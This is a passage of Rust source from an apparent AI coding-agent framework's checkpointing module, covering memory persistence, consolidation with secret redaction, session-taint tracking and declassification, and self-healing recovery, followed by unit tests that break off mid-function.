            if error_stats.total_errors > 0 {
                self.cognitive_state.episodic_memory.what_failed(
                    "self_improvement",
                    &format!(
                        "Observed {} errors with {} learned patterns ({} recovered).",
                        error_stats.total_errors,
                        error_stats.pattern_count,
                        error_stats.recovered_count
                    ),
                );
            }
        }

        let preferred_tools: Vec<String> = self
            .self_improvement
            .best_tools_for(self.learning_context())
            .into_iter()
            .filter(|(_, score)| *score >= 0.6)
            .take(3)
            .map(|(tool, score)| format!("{} ({:.0}% confidence)", tool, score * 100.0))
            .collect();
        if !preferred_tools.is_empty() {
            self.cognitive_state.episodic_memory.what_worked(
                "tool_selection",
                &format!(
                    "Preferred tools for similar tasks: {}",
                    preferred_tools.join(", ")
                ),
            );
        }

        // Save global episodic memory — using tokio::fs for async I/O
        // to avoid blocking the Tokio executor on synchronous filesystem I/O.
        // (The improvement engine is saved for every terminal outcome by
        // `record_terminal_telemetry`, not only here on completion.)
        let data_dir = self.learning_data_dir();

        // Serialize in the main thread (cheap), write to disk asynchronously (slow I/O)
        let memory_content = serde_json::to_string_pretty(&self.cognitive_state.episodic_memory)?;

        let memory_path = data_dir.join("global_episodic_memory.json");
        let content = memory_content;
        tokio::spawn(async move {
            if let Some(parent) = memory_path.parent() {
                if let Err(e) = crate::session::checkpoint::ensure_private_checkpoint_dir(parent) {
                    tracing::warn!("Failed to create episodic memory dir: {}", e);
                    return;
                }
            }
            if let Err(e) = crate::session::checkpoint::write_bytes_atomically(
                &memory_path,
                content.as_bytes(),
                0o600,
            ) {
                tracing::warn!("Failed to atomically save episodic memory: {}", e);
            } else {
                tracing::info!("Saved global episodic memory (background, atomic 0600)");
            }
        });

        Ok(())
    }

    /// Consolidate session memory — convert episodic experiences into
    /// long-term storage. This is the "sleep" cycle that compacts short-term
    /// session data into structured temporal records.
    #[cfg(feature = "consolidation")]
    fn consolidate_session_memory(&self) {
        use crate::consolidation::{CollectedItem, LongTermStore, SourceType};

        let checkpoint = match self.current_checkpoint.as_ref() {
            Some(cp) => cp,
            None => return,
        };

        // Collect tool call data as consolidation items
        let items: Vec<CollectedItem> = checkpoint
            .tool_calls
            .iter()
            .map(|tc| {
                let mut metadata = std::collections::HashMap::new();
                metadata.insert("tool".to_string(), tc.tool_name.clone());
                metadata.insert("success".to_string(), tc.success.to_string());
                if let Some(dur) = tc.duration_ms {
                    metadata.insert("duration_ms".to_string(), dur.to_string());
                }
                let raw_content =
                    tool_call_content_preview(&tc.tool_name, &tc.arguments, tc.success);
                let content = crate::safety::redact::redact_secrets(&raw_content).into_owned();
                let token_estimate = crate::token_count::estimate_content_tokens(&content);

                CollectedItem {
                    id: format!("tc-{}-{}", checkpoint.task_id, tc.timestamp.timestamp()),
                    timestamp: tc.timestamp,
                    content,
                    source_type: SourceType::ToolResult,
                    session_id: Some(checkpoint.task_id.clone()),
                    role: Some("tool".to_string()),
                    tool_name: Some(tc.tool_name.clone()),
                    file_refs: Vec::new(),
                    screenshot_refs: Vec::new(),
                    outcome: Some(tc.success),
                    token_estimate,
                    metadata,
                }
            })
            .collect();

        if items.is_empty() {
            return;
        }

        let Some(dir) = Self::consolidated_memory_dir() else {
            return;
        };

        // Store to disk (non-blocking)
        let store = LongTermStore::new(dir);

        let item_count = items.len();
        let task_id = checkpoint.task_id.clone();

        // Convert items to temporal records directly (skip LLM summarization for speed)
        let now = chrono::Utc::now();
        let records: Vec<crate::consolidation::TemporalRecord> =
            vec![crate::consolidation::TemporalRecord {
                id: format!("session-{}", truncate_bytes_char_boundary(&task_id, 16)),
                created_at: now,
                source_timestamps: items.iter().map(|i| i.timestamp).collect(),
                sequence_order: now.timestamp() as u64,
                causal_parents: Vec::new(),
                causal_children: Vec::new(),
                decay_score: 1.0,
                access_count: 0,
                last_accessed: now,
                content: crate::consolidation::CompactedContent {
                    summary: format!("Session {} with {} tool calls", task_id, item_count),
                    key_facts: items.iter().take(5).map(|i| i.content.clone()).collect(),
                    entities: items
                        .iter()
                        .filter_map(|i| i.tool_name.clone())
                        .chain(std::iter::once(task_id.clone()))
                        .collect::<std::collections::HashSet<_>>()
                        .into_iter()
                        .collect(),
                    actions: Vec::new(),
                    outcomes: Vec::new(),
                    insights: Vec::new(),
                },
                multimodal_refs: Vec::new(),
                source_ids: items.iter().map(|i| i.id.clone()).collect(),
                tags: vec!["session".to_string(), task_id.clone()],
                importance: crate::consolidation::RecordImportance::Normal,
                session_id: Some(task_id),
                metadata: std::collections::HashMap::new(),
            }];

        // Save in background
        tokio::spawn(async move {
            match store.store(&records).await {
                Ok(result) if !result.errors.is_empty() => {
                    tracing::warn!(
                        error_count = result.errors.len(),
                        stored = result.stored,
                        errors = ?result.errors,
                        "Memory consolidation completed with {} error(s) ({} of {} tool calls stored)",
                        result.errors.len(),
                        result.stored,
                        item_count
                    );
                }
                Ok(result) => {
                    tracing::info!(
                        "Consolidated {} tool calls into {} records",
                        item_count,
                        result.stored
                    );
                }
                Err(e) => {
                    tracing::warn!("Memory consolidation failed: {}", e);
                }
            }
        });
    }

    #[cfg(feature = "consolidation")]
    fn consolidated_memory_dir() -> Option<std::path::PathBuf> {
        if let Some(custom) = std::env::var_os("SELFWARE_CONSOLIDATED_MEMORY_DIR") {
            if !custom.is_empty() {
                return Some(std::path::PathBuf::from(custom));
            }
        }
        #[cfg(test)]
        {
            None
        }
        #[cfg(not(test))]
        {
            Some(
                dirs::data_local_dir()
                    .unwrap_or_else(|| std::path::PathBuf::from("."))
                    .join("selfware")
                    .join("consolidated_memory"),
            )
        }
    }

    /// Retrieve relevant long-term consolidated session records for `task`,
    /// bounded to a measured 300-token `<selfware_context_note>` block.
    #[cfg(feature = "consolidation")]
    pub(super) async fn recall_consolidated_memory_note(&self, task: &str) -> Option<String> {
        use crate::consolidation::LongTermStore;

        const CONSOLIDATED_MEMORY_BUDGET_TOKENS: usize = 300;
        let dir = Self::consolidated_memory_dir()?;
        if !dir.exists() {
            return None;
        }
        let store = LongTermStore::new(dir);
        let hits = store.retrieve(task, 3).await.ok()?;
        if hits.is_empty() {
            return None;
        }
        let mut lines = Vec::new();
        for rec in hits {
            if rec.content.key_facts.is_empty() {
                continue;
            }
            let facts = rec
                .content
                .key_facts
                .iter()
                .take(2)
                .cloned()
                .collect::<Vec<_>>()
                .join("; ");
            let line = format!("- {}: {}", rec.content.summary, facts);
            let candidate = if lines.is_empty() {
                line.clone()
            } else {
                format!("{}\n{}", lines.join("\n"), line)
            };
            let note = format!(
                "<selfware_context_note kind=consolidated_memory>\n## Prior Consolidated Sessions\n{candidate}\n</selfware_context_note>"
            );
            if crate::token_count::estimate_content_tokens(&note)
                > CONSOLIDATED_MEMORY_BUDGET_TOKENS
            {
                break;
            }
            lines.push(line);
        }
        if lines.is_empty() {
            return None;
        }
        Some(format!(
            "<selfware_context_note kind=consolidated_memory>\n## Prior Consolidated Sessions\n{}\n</selfware_context_note>",
            lines.join("\n")
        ))
    }

    /// Mark current task as failed
    pub(super) fn fail_checkpoint(&mut self, reason: &str) -> Result<()> {
        if self.has_terminal_journal_persisted() {
            debug!("Skipping fail_checkpoint: terminal journal already persisted on disk");
            return Ok(());
        }
        self.in_terminal_settlement
            .store(true, std::sync::atomic::Ordering::Release);
        let prev_status = self.current_checkpoint.as_ref().map(|c| c.status.clone());
        if let Some(plan) = self.cognitive_state.active_tactical_plan.as_mut() {
            plan.status = crate::cognitive::StepStatus::Failed;
        }
        self.cognitive_state
            .fail_operational_step(self.loop_control.current_step() + 1, reason);
        let final_step = self.loop_control.current_step();
        let final_iter = self.loop_control.current_iteration();
        let final_tokens = self.memory.total_tokens();
        self.refresh_persisted_evidence();
        if let Some(ref mut checkpoint) = self.current_checkpoint {
            checkpoint.set_status(TaskStatus::Failed);
            checkpoint.set_step(final_step);
            checkpoint.set_iteration(final_iter);
            checkpoint.set_messages(self.messages.clone());
            checkpoint.set_estimated_tokens(final_tokens);
            checkpoint.log_error(final_step, reason.to_string(), false);
            let task_id = checkpoint.task_id.clone();
            let tool_call_len = checkpoint.tool_calls.len();
            if let Some(ref manager) = self.checkpoint_manager {
                // Full write so the base reflects the terminal Failed/step.
                if let Err(err) = manager.save_final(checkpoint) {
                    if let Some(prev) = prev_status {
                        checkpoint.set_status(prev);
                    }
                    self.in_terminal_settlement
                        .store(false, std::sync::atomic::Ordering::Release);
                    return Err(err);
                }
                self.last_checkpoint_tool_calls = tool_call_len;
                self.last_checkpoint_persisted_at = Instant::now();
                self.checkpoint_persisted_once = true;
            }
            self.terminal_journal_task_id = Some(task_id);
            self.terminal_journal_persisted
                .store(true, std::sync::atomic::Ordering::Release);
        }
        Ok(())
    }

    /// Snapshot the monotonic union of any taint already recorded on
    /// `self.current_checkpoint`, live `self.session_taint`, supervised-subagent
    /// taint recorded on `self.run_supervisor`, and any active supervised-subagent
    /// task-local taint (`ML-04`, `P0 #3a`).
    pub(crate) fn effective_session_taint(
        &self,
    ) -> crate::safety::taint_airlock::SessionTaintState {
        let mut taint = self
            .current_checkpoint
            .as_ref()
            .map(|cp| cp.session_taint.clone())
            .unwrap_or_default();
        taint.merge(&self.session_taint);
        taint.merge(&self.run_supervisor.recorded_session_taint());
        if let Some(inherited) =
            crate::supervision::run_supervisor::current_inherited_subagent_taint()
        {
            taint.merge(&inherited);
        }
        taint
    }

    /// True when active session taint has advanced beyond what
    /// `self.current_checkpoint` last recorded.
    pub(crate) fn has_unpersisted_taint(&self) -> bool {
        let effective = self.effective_session_taint();
        if !effective.is_tainted() && effective.provenance.is_empty() {
            return false;
        }
        self.current_checkpoint
            .as_ref()
            .is_none_or(|cp| cp.session_taint != effective)
    }

    /// Propagate `self.session_taint` onto shared runtime handles (`SubagentTool`
    /// and any active supervised-subagent task-local scope) after checkpoint or
    /// self-healing restore so child subagents inherit active session taint (`ML-04`).
    pub(crate) fn propagate_session_taint_handles(&mut self) {
        if !self.session_taint.is_tainted() {
            return;
        }
        let taint_handle = std::sync::Arc::new(std::sync::RwLock::new(self.session_taint.clone()));
        self.tools.configure_subagent_tool_with_taint(
            std::sync::Arc::clone(&self.run_supervisor),
            self.config.clone(),
            self.subagent_depth,
            self.max_subagent_depth,
            None,
            Some(taint_handle),
        );
        crate::supervision::run_supervisor::record_current_subagent_taint(&self.session_taint);
    }

    /// Rebind `SubagentTool` with a clean `SessionTaintState` handle after an
    /// explicit interactive foreground `/taint clear`.
    pub(crate) fn reset_session_taint_handles(&mut self) {
        let clean_handle = std::sync::Arc::new(std::sync::RwLock::new(
            crate::safety::taint_airlock::SessionTaintState::default(),
        ));
        self.tools.configure_subagent_tool_with_taint(
            std::sync::Arc::clone(&self.run_supervisor),
            self.config.clone(),
            self.subagent_depth,
            self.max_subagent_depth,
            None,
            Some(clean_handle),
        );
    }

    /// Atomically declassify session taint across live `self.session_taint`,
    /// `self.current_checkpoint`, on-disk `CheckpointManager`, `SubagentTool`, and
    /// `RunSupervisor` upon a genuine foreground interactive `/taint clear` (`P0 #3a`).
    ///
    /// Fails closed (preserving in-memory taint) if persisting the cleared checkpoint
    /// to disk fails, so disk and memory can never diverge.
    pub fn declassify_session_taint_by_interactive_user(&mut self) -> Result<usize> {
        if self.supervised_background
            || self.subagent_depth > 0
            || crate::supervision::run_supervisor::is_in_supervised_subagent_scope()
            || matches!(
                self.config.execution_mode,
                crate::config::ExecutionMode::Daemon
            )
        {
            anyhow::bail!(
                "Refused `/taint clear`: declassification requires a genuine foreground interactive user command."
            );
        }

        let active_children = self.run_supervisor.active_running_count();
        if active_children > 0 {
            anyhow::bail!(
                "Refused `/taint clear`: {active_children} background subagent(s) are still active; wait for settlement or cancel them (`/agents cancel`) before declassifying taint."
            );
        }

        let effective = self.effective_session_taint();
        if !effective.is_tainted() {
            return Ok(0);
        }
        let origins = effective.provenance.len();

        // Persist the cleared checkpoint to disk BEFORE clearing in-memory taint so a
        // disk write failure fails closed and never leaves memory clean while disk stays tainted.
        let persisted_clean_cp = if let Some(ref cp) = self.current_checkpoint {
            let mut clean_cp = cp.clone();

            let sync_version_and_persist =
                |mgr: &CheckpointManager, target: &mut TaskCheckpoint| -> Result<()> {
                    if mgr.exists(&target.task_id) {
                        let on_disk = mgr.load(&target.task_id).context(
                        "Failed to hydrate on-disk checkpoint before persisting declassification",
                    )?;
                        if on_disk.version > target.version {
                            target.version = on_disk.version;
                        }
                        if on_disk.updated_at > target.updated_at {
                            target.updated_at = on_disk.updated_at;
                        }
                    }
                    target.declassify_session_taint_by_interactive_user();
                    mgr.save_final(target)
                        .context("Failed to persist declassified checkpoint to disk")
                };

            if let Some(ref manager) = self.checkpoint_manager {
                sync_version_and_persist(manager, &mut clean_cp)?;
            } else {
                let default_mgr = CheckpointManager::default_path().context(
                    "Failed to open default checkpoint directory to declassify session taint",
                )?;
                if default_mgr.exists(&clean_cp.task_id) {
                    sync_version_and_persist(&default_mgr, &mut clean_cp)?;
                    self.checkpoint_manager = Some(default_mgr);
                } else {
                    clean_cp.declassify_session_taint_by_interactive_user();
                }
            }
            Some(clean_cp)
        } else {
            None
        };

        self.session_taint.declassify_by_interactive_user();
        if let Some(clean_cp) = persisted_clean_cp {
            self.current_checkpoint = Some(clean_cp);
        }
        self.run_supervisor
            .declassify_session_taint_by_interactive_user();
        self.reset_session_taint_handles();

        #[cfg(feature = "resilience")]
        if self.config.continuous_work.auto_recovery {
            let desc = self
                .current_checkpoint
                .as_ref()
                .map(|cp| cp.task_description.clone())
                .unwrap_or_else(|| self.current_task_context.clone());
            self.record_self_healing_checkpoint(&desc);
        }

        Ok(origins)
    }

    #[cfg(feature = "resilience")]
    pub(super) fn record_self_healing_checkpoint(&self, task_description: &str) {
        if !self.config.continuous_work.auto_recovery {
            return;
        }

        let state = serde_json::json!({
            "task_description": task_description,
            "current_step": self.loop_control.current_step(),
            "messages": self.messages,
            "tool_calls": self.current_checkpoint.as_ref().map(|checkpoint| &checkpoint.tool_calls),
            "session_taint": self.effective_session_taint(),
        });

        let checkpoint_id = self.self_healing.checkpoint("agent_loop_checkpoint", state);
        debug!("Self-healing checkpoint saved: {}", checkpoint_id);
    }

    #[cfg(feature = "resilience")]
    fn apply_self_healing_checkpoint_state(&mut self, state: &serde_json::Value) -> bool {
        let Some(messages_value) = state.get("messages").cloned() else {
            return false;
        };

        let Ok(mut messages) = serde_json::from_value::<Vec<Message>>(messages_value) else {
            return false;
        };
        let logs = state
            .get("tool_calls")
            .cloned()
            .and_then(|value| {
                serde_json::from_value::<Vec<crate::checkpoint::ToolCallLog>>(value).ok()
            })
            .unwrap_or_default();
        Self::repair_dangling_assistant_tool_calls(&mut messages, &logs);
        self.sanitize_restored_tool_messages(&mut messages, &logs);
        self.messages = messages;

        if let Some(saved_taint) = state.get("session_taint").cloned().and_then(|value| {
            serde_json::from_value::<crate::safety::taint_airlock::SessionTaintState>(value).ok()
        }) {
            self.session_taint.merge(&saved_taint);
            if let Some(ref mut cp) = self.current_checkpoint {
                cp.session_taint.merge(&self.session_taint);
            }
            self.propagate_session_taint_handles();
        }

        if let Some(step) = state.get("current_step").and_then(|v| v.as_u64()) {
            // A typed refusal, never a panic: keep the restored messages and
            // let the loop continue from its current state.
            if let Err(e) = self.loop_control.transition_to(AgentState::Executing {
                step: step as usize,
            }) {
                warn!("self-healing restore: {e}");
            }
        }

        true
    }

    #[cfg(feature = "resilience")]
    pub(super) fn restore_from_self_healing_checkpoint(&mut self) -> bool {
        let Some(state) = self.self_healing.restore(None) else {
            return false;
        };

        if self.apply_self_healing_checkpoint_state(&state) {
            self.self_healing.record_restore_applied();
            true
        } else {
            false
        }
    }

    #[cfg(feature = "resilience")]
    pub(super) async fn try_self_healing_recovery(&mut self, error: &str, context: &str) -> bool {
        if !self.config.continuous_work.auto_recovery {
            return false;
        }

        // If a prior checkpoint restore was awaiting confirmation on the next step
        // and another recovery error fired first, mark that prior restore failed so
        // `SelfHealingEngine` escalates instead of repeating the same restore.
        self.fail_pending_self_healing_recovery();

        // Refresh the fallback handler against the latest live `self.config`
        // so dynamically configured or already-switched profiles are evaluated accurately.
        Self::install_self_healing_fallback_handler(&self.self_healing, &self.config);

        let messages_before = self.messages.len();
        let tokens_before = self.estimate_messages_tokens();
        let native_fc_before = self.config.agent.native_function_calling;

        let occurrence = ErrorOccurrence::new("agent_execution_error", error, context);
        let Some(execution) = self.self_healing.handle_error(occurrence).await else {
            return false;
        };

        if !execution.success && !execution.deferred_to_caller {
            warn!(
                "Self-healing strategy '{}' failed: {:?}",
                execution.strategy, execution.error
            );
            return false;
        }

        for action in &execution.actions_executed {
            if !matches!(
                action.as_str(),
                "retry"
                    | "restore"
                    | "restart"
                    | "RestoreCheckpoint"
                    | "Restart"
                    | "fallback"
                    | "Fallback"
                    | "clear_cache"
                    | "reset_state"
                    | "compress_context"
                    | "switch_parsing_mode"
            ) {
                warn!(
                    "Self-healing strategy '{}' emitted unapplied action '{}'",
                    execution.strategy, action
                );
                self.self_healing
                    .confirm_recovery_outcome(&execution, false);
                return false;
            }
        }

        let requested_restore = execution.restored_checkpoint.is_some()
            || execution.actions_executed.iter().any(|a| {
                matches!(
                    a.as_str(),
                    "restore" | "restart" | "RestoreCheckpoint" | "Restart"
                )
            })
            || self.messages.is_empty();
        let restored = if requested_restore {
            if let Some(ref ckpt) = execution.restored_checkpoint {
                self.apply_self_healing_checkpoint_state(&ckpt.state)
            } else {
                self.restore_from_self_healing_checkpoint()
            }
        } else {
            false
        };
        if requested_restore && !restored {
            warn!(
                "Self-healing strategy '{}' required checkpoint restore, but no valid checkpoint state was applied",
                execution.strategy
            );
            self.self_healing
                .confirm_recovery_outcome(&execution, false);
            return false;
        }

        let requested_fallback = execution.fallback_target.is_some()
            || execution
                .actions_executed
                .iter()
                .any(|a| a.eq_ignore_ascii_case("fallback"));
        if requested_fallback {
            let target = execution
                .fallback_target
                .clone()
                .unwrap_or_else(|| "backup".to_string());
            let directive = crate::self_healing::RecoveryDirective::Action(
                crate::self_healing::RecoveryAction::Fallback { target },
            );
            match self.apply_recovery_action(&directive).await {
                Ok(true) => {}
                Ok(false) | Err(_) => {
                    warn!(
                        "Self-healing strategy '{}' signaled fallback without switching endpoint/profile",
                        execution.strategy
                    );
                    self.self_healing
                        .confirm_recovery_outcome(&execution, false);
                    return false;
                }
            }
        }

        let requested_compress = execution
            .actions_executed
            .iter()
            .any(|a| a == "compress_context");
        if requested_compress {
            let target_tokens = self.max_context_tokens.max(1024);
            if self.compress_to_structured_summary(target_tokens) {
                info!(
                    "Self-healing recovery '{}' dropped older turns for codebase-map listing (target {} tokens)",
                    execution.strategy, target_tokens
                );
            } else if execution.actions_executed.len() == 1 && !restored {
                warn!(
                    "Self-healing recovery '{}' requested compress_context, but history was already within {} tokens or had nothing to drop",
                    execution.strategy, target_tokens
                );
                self.self_healing
                    .confirm_recovery_outcome(&execution, false);
                return false;
            }
        }

        let requested_switch_parsing = execution
            .actions_executed
            .iter()
            .any(|a| a == "switch_parsing_mode");
        if requested_switch_parsing {
            if self.config.agent.native_function_calling {
                self.config.agent.native_function_calling = false;
                info!(
                    "Self-healing recovery '{}' switched native_function_calling to false (XML tool fallback)",
                    execution.strategy
                );
            } else if execution.actions_executed.len() == 1 && !restored {
                warn!(
                    "Self-healing recovery '{}' requested switch_parsing_mode, but native_function_calling was already false",
                    execution.strategy
                );
                self.self_healing
                    .confirm_recovery_outcome(&execution, false);
                return false;
            }
        }

        let await_next_step = execution.deferred_to_caller
            && !requested_fallback
            && !requested_compress
            && !requested_switch_parsing;
        if await_next_step {
            if requested_restore && (!restored || self.messages.is_empty()) {
                self.self_healing
                    .confirm_recovery_outcome(&execution, false);
                warn!(
                    "Self-healing recovery '{}' failed structural checkpoint restore validation",
                    execution.strategy
                );
                return false;
            }
            // Defer positive confirmation of checkpoint restore or retry backoff until
            // the retried execution step actually succeeds (or confirm `false` if it fails).
            self.self_healing
                .set_pending_agent_recovery(execution.clone());
        } else if !self.confirm_self_healing_outcome(
            &execution,
            messages_before,
            tokens_before,
            native_fc_before,
            restored,
        ) {
            warn!(
                "Self-healing recovery '{}' failed post-apply outcome confirmation",
                execution.strategy
            );
            return false;
        }

        if restored {
            info!(
                "Self-healing recovery '{}' restored agent state (actions: {:?})",
                execution.strategy, execution.actions_executed
            );
        } else {
            info!(
                "Self-healing recovery '{}' succeeded without state restore (actions: {:?})",
                execution.strategy, execution.actions_executed
            );
        }

        true
    }

    /// Mark any unconfirmed checkpoint-restore recovery as failed when another
    /// recovery error occurs before a subsequent execution step succeeds.
    #[cfg(feature = "resilience")]
    pub(super) fn fail_pending_self_healing_recovery(&self) {
        if let Some(pending) = self.self_healing.take_pending_agent_recovery() {
            self.self_healing.confirm_recovery_outcome(&pending, false);
        }
    }

    /// Call after a successful agent step to confirm any pending checkpoint-restore
    /// recovery and reset retry backoff state, so the next failure starts fresh.
    #[cfg(feature = "resilience")]
    pub(super) fn reset_self_healing_retry(&self) {
        if let Some(pending) = self.self_healing.take_pending_agent_recovery() {
            self.self_healing.confirm_recovery_outcome(&pending, true);
        }
        self.self_healing
            .reset_retry("agent_execution_error", "run_task");
        self.self_healing
            .reset_retry("agent_execution_error", "continue_execution");
        self.self_healing
            .reset_retry("agent_execution_error", "run_execution_loop");
    }
}

/// Paths written by the successful file-writing calls on record, in first-
/// write order, deduplicated. Source of both the resumed files-changed
/// evidence and the workspace-refresh note.
pub(super) fn prior_segment_written_paths(
    tool_calls: &[crate::checkpoint::ToolCallLog],
) -> Vec<String> {
    let mut paths: Vec<String> = Vec::new();
    for tool_call in tool_calls {
        if !tool_call.success {
            continue;
        }
        let Ok(args) = serde_json::from_str::<serde_json::Value>(&tool_call.arguments) else {
            continue;
        };
        for path in super::tool_dispatch::written_paths_for_tool_call(&tool_call.tool_name, &args) {
            let path = path.to_string_lossy().to_string();
            if !paths.contains(&path) {
                paths.push(path);
            }
        }
    }
    paths
}

/// Most paths the workspace-refresh note lists by name; the rest are counted.
const WORKSPACE_REFRESH_MAX_PATHS: usize = 30;

/// The short directive injected into a resumed context listing the files
/// earlier segments wrote, or `None` when they wrote nothing. The listing is
/// what the checkpoint RECORDS as written — the note tells the model to
/// re-read rather than asserting the current on-disk content.
pub(super) fn workspace_refresh_note(written: &[String]) -> Option<String> {
    if written.is_empty() {
        return None;
    }
    let shown: Vec<String> = written
        .iter()
        .take(WORKSPACE_REFRESH_MAX_PATHS)
        .map(|p| format!("- {p}"))
        .collect();
    let more = written.len().saturating_sub(shown.len());
    let more_line = if more > 0 {
        format!("\n- … and {more} more")
    } else {
        String::new()
    };
    Some(format!(
        "<selfware_system_directive>\n\
         Resumed from a checkpoint. Earlier segment(s) of this task already wrote, edited or deleted \
         these files (per the checkpoint log):\n{}{more_line}\n\
         Re-read a file (file_read) before changing it; do NOT recreate or rewrite one of \
         these from scratch without reading its current contents first.\n\
         </selfware_system_directive>",
        shown.join("\n")
    ))
}

/// Restore the persisted hard budget caps into `config` on resume, but only for
/// caps the resume command did not itself supply — a re-passed CLI/env flag
/// (already reflected in `config.agent.max_*`) wins over the persisted value.
fn restore_budget_caps_from_checkpoint(
    config: &mut crate::config::Config,
    checkpoint: &TaskCheckpoint,
) {
    if config.agent.max_budget_tokens.is_none() {
        config.agent.max_budget_tokens = checkpoint.max_budget_tokens;
    }
    if config.agent.max_wall_secs.is_none() {
        config.agent.max_wall_secs = checkpoint.max_wall_secs;
    }
    if config.agent.max_cost_usd.is_none() {
        config.agent.max_cost_usd = checkpoint.max_cost_usd;
    }
}

/// Byte-truncate `s` to at most `max_bytes`, backing off to a UTF-8 char
/// boundary. A raw `&s[..n]` byte slice PANICS when `n` lands mid-codepoint
/// — which is exactly what happened to `consolidate_session_memory` on every
/// successful task whose logged tool-call args straddled byte 200.
#[cfg(feature = "consolidation")]
fn truncate_bytes_char_boundary(s: &str, max_bytes: usize) -> &str {
    if s.len() <= max_bytes {
        return s;
    }
    let mut end = max_bytes;
    while !s.is_char_boundary(end) {
        end -= 1;
    }
    &s[..end]
}

/// One-line consolidation preview of a logged tool call, with the args
/// truncated char-boundary-safely (multibyte args must never panic).
#[cfg(feature = "consolidation")]
fn tool_call_content_preview(tool_name: &str, arguments: &str, success: bool) -> String {
    format!(
        "Tool: {} | Args: {} | Success: {}",
        tool_name,
        truncate_bytes_char_boundary(arguments, 200),
        success,
    )
}

#[cfg(test)]
#[path = "../../tests/unit/agent/checkpointing/checkpointing_test.rs"]
mod budget_cap_restore_tests;

#[cfg(test)]
#[path = "../../tests/unit/agent/checkpointing/checkpointing_main_test.rs"]
mod tests;

#[cfg(test)]
#[path = "../../tests/unit/agent/checkpointing/checkpointing_resume_budget_test.rs"]
mod resume_budget_tests;

#[cfg(test)]
#[path = "../../tests/unit/agent/checkpointing/checkpointing_resume_chain_test.rs"]
mod resume_chain_tests;

#[cfg(test)]
#[path = "../../tests/unit/agent/checkpointing/checkpointing_resume_verification_test.rs"]
mod resume_verification_tests;

#[cfg(all(test, feature = "consolidation"))]
#[path = "../../tests/unit/agent/checkpointing/checkpointing_consolidate_utf8_test.rs"]
mod consolidate_utf8_tests;

#[cfg(test)]
#[path = "../../tests/unit/agent/checkpointing/checkpointing_trust_test.rs"]
mod trust_tests;

#[cfg(test)]
mod shard_e_checkpoint_tests {
    use super::*;
    use crate::api::types::{ToolCall, ToolFunction};

    fn native_call(id: &str, name: &str, args: &str) -> ToolCall {
        ToolCall {
            id: id.to_string(),
            call_type: "function".to_string(),
            function: ToolFunction {
                name: name.to_string(),
                arguments: args.to_string(),
            },
        }
    }

    #[test]
    fn repair_dangling_assistant_tool_calls_completes_partial_native_batch() {
        let mut assistant_msg = Message::assistant("");
        assistant_msg.tool_calls = Some(vec![
            native_call("call_1", "file_read", r#"{"path":"a.rs"}"#),
            native_call("call_2", "grep_search", r#"{"pattern":"foo"}"#),
            native_call("call_3", "shell_exec", r#"{"command":"ls"}"#),
        ]);

        // Only 1 of the 3 native tool_calls persisted its role="tool" message before crash.
        let mut messages = vec![
            Message::user("inspect project"),
            assistant_msg,
            Message::tool(r#"{"content":"fn a() {}"}"#, "call_1"),
        ];

        Agent::repair_dangling_assistant_tool_calls(&mut messages, &[]);
        assert_eq!(messages.len(), 5);
        assert_eq!(messages[2].role, "tool");
        assert_eq!(messages[2].tool_call_id.as_deref(), Some("call_1"));
        assert_eq!(messages[3].role, "tool");
        assert_eq!(messages[3].tool_call_id.as_deref(), Some("call_2"));
        assert!(messages[3].content.text().contains("grep_search"));
        assert!(messages[3].content.text().contains("interrupted"));
        assert_eq!(messages[4].role, "tool");
        assert_eq!(messages[4].tool_call_id.as_deref(), Some("call_3"));
        assert!(messages[4].content.text().contains("shell_exec"));

        // Calling repair again on a complete batch is a no-op.
        Agent::repair_dangling_assistant_tool_calls(&mut messages, &[]);
        assert_eq!(messages.len(), 5);
    }

    #[cfg(feature = "resilience")]
    #[tokio::test]
    async fn try_self_healing_recovery_restores_checkpoint_on_parse_error_and_rejects_auth_noop() {
        let mut config = crate::config::Config::default();
        config.continuous_work.auto_recovery = true;
        let mut agent = Agent::new(config).await.expect("agent builds");

        agent.messages.push(Message::user("clean checkpoint turn"));
        let clean_len = agent.messages.len();
        agent.record_self_healing_checkpoint("parse_test");

        // Mutate messages after checkpoint, then trigger ParseError ("invalid json"):
        // primary strategy is RestoreCheckpoint, which must restore `agent.messages`!
        agent
            .messages
            .push(Message::assistant("corrupted unparseable tail"));
        assert_eq!(agent.messages.len(), clean_len + 1);

        let healed = agent
            .try_self_healing_recovery("invalid json: unexpected token", "run_execution_loop")
            .await;
        assert!(
            healed,
            "ParseError with valid checkpoint must restore and return true"
        );
        assert_eq!(
            agent.messages.len(),
            clean_len,
            "RestoreCheckpoint must actually apply the saved messages back onto the agent"
        );

        // AuthError ("401 Unauthorized") has only Fallback("backup") with no fallback profile:
        // must return false instead of claiming a no-op heal!
        let auth_healed = agent
            .try_self_healing_recovery("401 Unauthorized", "run_execution_loop")
            .await;
        assert!(
            !auth_healed,
            "AuthError fallback without an applied failover target must return false"
        );
    }

    #[cfg(feature = "resilience")]
    #[tokio::test]
    async fn try_self_healing_recovery_switches_to_configured_backup_profile_on_auth_error() {
        let mut config = crate::config::Config {
            endpoint: "http://127.0.0.1:18080/v1".to_string(),
            model: "primary-model".to_string(),
            api_key: Some(crate::config::RedactedString::new("primary-bad-key")),
            ..Default::default()
        };
        config.continuous_work.auto_recovery = true;
        config.models.insert(
            "backup".to_string(),
            crate::config::ModelProfile {
                endpoint: "http://127.0.0.1:19090/v1".to_string(),
                model: "backup-model".to_string(),
                api_key: Some(crate::config::RedactedString::new("backup-good-key")),
                max_tokens: 4096,
                temperature: 0.2,
                modalities: vec!["text".to_string()],
                context_length: 65536,
                extra_body: None,
                native_function_calling: Some(true),
                max_retries: None,
                response_timeout_floor_secs: None,
            },
        );
        let mut agent = Agent::new(config).await.expect("agent builds");

        let healed = agent
            .try_self_healing_recovery("401 Unauthorized", "run_execution_loop")
            .await;
        assert!(
            healed,
            "AuthError with a configured backup profile must switch and return true"
        );
        assert_eq!(agent.config.endpoint, "http://127.0.0.1:19090/v1");
        assert_eq!(agent.config.model, "backup-model");
        assert_eq!(
            agent.config.api_key.as_ref().map(|k| k.expose()),
            Some("backup-good-key")
        );

        // Once already running on the backup profile with no other fallback
        // configured, another AuthError must fail closed instead of looping.
        let healed_again = agent
            .try_self_healing_recovery("401 Unauthorized", "run_execution_loop")
            .await;
        assert!(
            !healed_again,
            "second AuthError with no remaining fallback profile must return false"
        );
    }

    #[cfg(feature = "resilience")]
    #[tokio::test]
    async fn try_self_healing_recovery_defers_checkpoint_confirmation_until_next_step_or_escalates()
    {
        let mut config = crate::config::Config::default();
        config.continuous_work.auto_recovery = true;
        let mut agent = Agent::new(config).await.expect("agent builds");

